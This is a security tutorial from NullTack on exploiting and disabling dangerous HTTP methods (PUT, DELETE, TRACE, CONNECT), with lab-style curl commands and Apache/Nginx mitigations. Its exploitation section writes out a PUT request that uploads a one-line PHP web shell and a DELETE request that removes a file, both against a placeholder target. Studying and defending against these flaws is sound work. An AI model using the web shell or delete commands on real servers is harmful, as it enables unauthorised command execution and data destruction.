# Exploiting Dangerous HTTP Methods in Web Applications

*NullTack — by Anmar (AnmaR). Companion write-up for the Dangerous HTTP Methods Lab.*

## Introduction

As bug-bounty hunters and security engineers you have heard the advice to disable dangerous
HTTP methods. This write-up shows **why** and **how** they are exploited, and how to shut them
down. Topics: identifying dangerous methods, exploiting them, and real-world scenarios.

## Understanding HTTP methods

| Method | Purpose | Potential risk |
|---|---|---|
| GET | Retrieve a resource | Data leakage via insecure URLs |
| HEAD | Headers only | Metadata exposure |
| POST | Submit data | Injection (SQLi, XSS) |
| PUT | Upload / replace a resource | Overwriting files, uploading a web shell |
| DELETE | Remove a resource | Unauthorised deletion / DoS |
| OPTIONS | List supported methods | Discloses server capabilities |
| TRACE | Echo the request | Cross-Site Tracing (XST) |
| CONNECT | Open a tunnel | Proxy abuse / firewall bypass |

## Methods to watch

- **PUT** — attackers upload malicious files or replace critical resources.
- **DELETE** — misuse leads to unauthorised deletion.
- **CONNECT** — tunnels through proxies, bypassing controls.

Real-world impact: full server compromise, defacement, data exfiltration, persistent backdoors.

## Exploitation techniques

**1. Enumerate enabled methods**
```bash
curl -X OPTIONS http://<TARGET_IP> -i
```
Look for PUT, DELETE, CONNECT in the `Allow` header. Cross-check with Nmap `http-methods` and Burp.

**2. Exploit PUT (web shell)**
```bash
curl -X PUT -d '<?php system($_GET["cmd"]); ?>' http://<TARGET_IP>/shell.php
```
Then request the uploaded shell to run commands.

**3. Exploit DELETE**
```bash
curl -X DELETE http://<TARGET_IP>/important-file
```

**4. TRACE / XST** — send a TRACE request and confirm the server echoes your headers and cookies.

**5. CONNECT** — a working handler turns the host into an open proxy. Study detection and refuse it.

## Prevention and mitigation

1. **Disable unnecessary methods.**
   - Apache: `<LimitExcept GET POST> Require all denied </LimitExcept>`
   - Nginx: `location / { limit_except GET POST { deny all; } }`
2. **Disable TRACE:** `TraceEnable off`.
3. **Never execute an upload directory** — serve it with no PHP handler.
4. **Authentication & authorization** on sensitive endpoints.
5. **WAF + log monitoring** for unusual method usage.

## Conclusion

These bugs look simple but lead to full compromise. Organisations: prevent through configuration
and monitoring. Hunters: always check for misconfigured methods.

---
© 2026 NullTack — nulltack.com · Author: Anmar (AnmaR) · For authorised use only.
